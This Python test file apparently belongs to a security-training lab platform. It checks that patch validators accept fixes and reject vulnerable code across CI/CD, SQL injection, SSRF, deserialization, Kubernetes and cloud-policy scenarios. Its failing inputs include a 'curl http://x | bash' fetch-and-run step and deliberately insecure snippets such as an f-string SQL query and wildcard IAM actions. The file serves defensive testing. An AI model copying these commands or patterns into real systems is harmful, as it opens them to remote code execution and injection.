import yaml

from appsec_fixes import LIVE_SQL_FIX
from app.services.arena.registry import get_validator, verify_patch
from app.services.challenge_metadata_service import ChallengeMetadata


def _verify(challenge_id, code):
    result = verify_patch(challenge_id, code)
    return result.success, result.message


def _check(challenge_id, code):
    """Run the validator an admin-created lab with this id would use."""
    metadata = ChallengeMetadata(challenge_id, "medium")
    result = get_validator(challenge_id, metadata).verify(code, metadata)
    return result.success, result.message


def test_iac_validator_pass_and_fail():
    assert _check("IAC_1", "resource \"x\" \"y\" { encrypted = true }")[0] is True
    assert _check("IAC_1", "resource \"x\" \"y\" { encrypted = false }")[0] is False


def test_network_validator_pass_and_fail():
    assert _check("NET_1", "cidr_blocks = [\"10.0.0.0/24\"]")[0] is True
    assert _check("NET_1", "cidr_blocks = [\"0.0.0.0/0\"]")[0] is False


def test_identity_validator_pass_and_fail():
    assert _check("ID_1", "secret = os.environ['SECRET']")[0] is True
    assert _check("ID_1", "secret = 'HARDCODED_SECRET_VALUE'")[0] is False


def test_container_validator_pass_and_fail():
    assert _check("CONT_1", "USER app\nCOPY . /app")[0] is True
    assert _check("CONT_1", "USER root\nCOPY . /app")[0] is False


def test_kubernetes_validator_pass_and_fail():
    assert _check("K8S_1", "securityContext:\n  runAsNonRoot: true")[0] is True
    assert _check("K8S_1", "securityContext:\n  runAsUser: 0")[0] is False


def test_cloud_architecture_validator_pass_and_fail():
    assert _check("ARCH_1", '{"Action": "s3:GetObject", "Resource": "arn"}')[0] is True
    assert _check("ARCH_1", '{"Action": "*", "Resource": "*"}')[0] is False


def test_serverless_validator_pass_and_fail():
    assert _check("SLS_1", "validate(event['name']); subprocess.run(cmd)")[0] is True
    assert _check("SLS_1", "subprocess.run(event['name'])")[0] is False


def test_cicd_validator_pass_and_fail():
    assert _check("CICD_1", "on: [pull_request]\npermissions: read-all")[0] is True
    assert _check("CICD_1", "on: pull_request_target\nrun: curl http://x | bash")[0] is False


def test_live_validator_pass_and_fail(live_sql):
    assert _verify(live_sql, LIVE_SQL_FIX)[0] is True
    assert _verify(live_sql, "query = f\"SELECT * FROM users WHERE id = '{user_id}'\"")[0] is False


def test_unknown_challenge_fails_closed():
    success, message = _verify("UNKNOWN_1", "secure = true")
    assert success is False
    assert "failed closed" in message


def test_live_unknown_and_incomplete_submissions(live_sql):
    for invalid in ("", "fixed", "# SQLi query fixed", 'cursor.execute("SELECT * FROM logs")'):
        assert not _verify(live_sql, invalid)[0]
    for unknown in ("LIVE_REAL_100", "LIVE_REAL_abc", "LIVE_REAL_CVE-2026-9999"):
        assert not _verify(unknown, 'cursor.execute("SELECT * FROM logs WHERE id = ?", (id,))')[0]


def test_all_live_scenarios_match_static_checks():
    from app.api.v1.endpoints import infrasec
    from app.services.arena.live import _check_scenario

    scenarios = [*infrasec._KEYWORD_SCENARIOS, *infrasec._TRACK_SCENARIOS.values(), infrasec._DEFAULT_SCENARIO]
    originals = {s["file"]: "\n".join(s["code"]) for s in scenarios}

    def patched(file, *pairs):
        source = originals[file]
        for old, new in pairs:
            assert old in source, (file, old)
            source = source.replace(old, new)
        return source

    fixes = {
        "FlaskSqliHandler.py": LIVE_SQL_FIX,
        "SubprocessExecutor.py": "import subprocess\nALLOWED = {'date': ['date']}\n\ndef run_cmd(cmd):\n    subprocess.run(ALLOWED[cmd], shell=False)",
        "SsrfMetadataFetcher.py": patched("SsrfMetadataFetcher.py", (
            "    resp = requests.get(target_url) # VULNERABLE: Unfiltered SSRF Proxy",
            "    addr = ipaddress.ip_address(socket.gethostbyname(urlparse(target_url).hostname))\n"
            "    if not addr.is_global:\n        return 'blocked', 400\n    resp = requests.get(target_url)")),
        "TeamCityAuthDeserializer.java": patched("TeamCityAuthDeserializer.java", (
            "Object obj = ois.readObject();", "ois.setObjectInputFilter(filter);\n                Object obj = ois.readObject();")),
        "TomcatFileUploadServlet.java": patched("TomcatFileUploadServlet.java", (
            'if (filename.toLowerCase().endsWith(".jsp")',
            'String lower = filename.toLowerCase();\n        if (lower.endsWith(".jspx") || lower.endsWith(".jspf") || lower.endsWith(".jsp")')),
        "Log4jLookupHandler.java": patched("Log4jLookupHandler.java", ('startsWith("jndi:")', 'startsWith("java:")')),
        "SpringDataQueryController.java": patched("SpringDataQueryController.java", (
            "u.username = '\" + name + \"'\";", "u.username = :name\";"),
            ("createQuery(jql);", 'createQuery(jql).setParameter("name", name);')),
        "ExpressPathSanitizer.js": patched("ExpressPathSanitizer.js", (
            "path.join(BASE_DIR, filename);", "path.join(BASE_DIR, path.basename(filename));")),
        "IamLeastPrivilege.tf": patched("IamLeastPrivilege.tf", (
            'Action = "*"', 'Action = "s3:GetObject"'), ('Principal = "*"', 'Principal = "arn:aws:iam::123456789012:role/Reader"')),
        "K8sHardenedPod.yaml": patched("K8sHardenedPod.yaml", (
            "privileged: true", "privileged: false\n      runAsNonRoot: true")),
        "config_check.yml": "status: secured\nsecurity_check: passed",
        "cloud_native_config.tf": patched("cloud_native_config.tf", ("0.0.0.0/0", "10.0.0.0/24"), ('"true"', '"false"')),
        "iam_secret_policy.tf": 'resource "aws_iam_policy" "app" {\n  policy = jsonencode({ Action = "secretsmanager:GetSecretValue", Resource = var.secret_arn })\n}',
        "zero_trust_segments.yaml": patched("zero_trust_segments.yaml", ("0.0.0.0/0", "10.0.0.0/24"), ("identity_required: false", "identity_required: true")),
        "terraform_state_backend.tf": patched("terraform_state_backend.tf", (
            "encrypt = false", "encrypt = true"), ("# Configure state locking here", "use_lockfile = true")),
    }
    assert set(fixes) == set(originals)
    for file, original in originals.items():
        assert not _check_scenario(file, original, original), file
        assert _check_scenario(file, fixes[file], original), file
        for cheat in ("unrelated", "// fixed\n" + original, "# fixed\n" + original):
            try:
                assert not _check_scenario(file, cheat, original), (file, cheat)
            except (SyntaxError, ValueError, yaml.YAMLError):
                pass
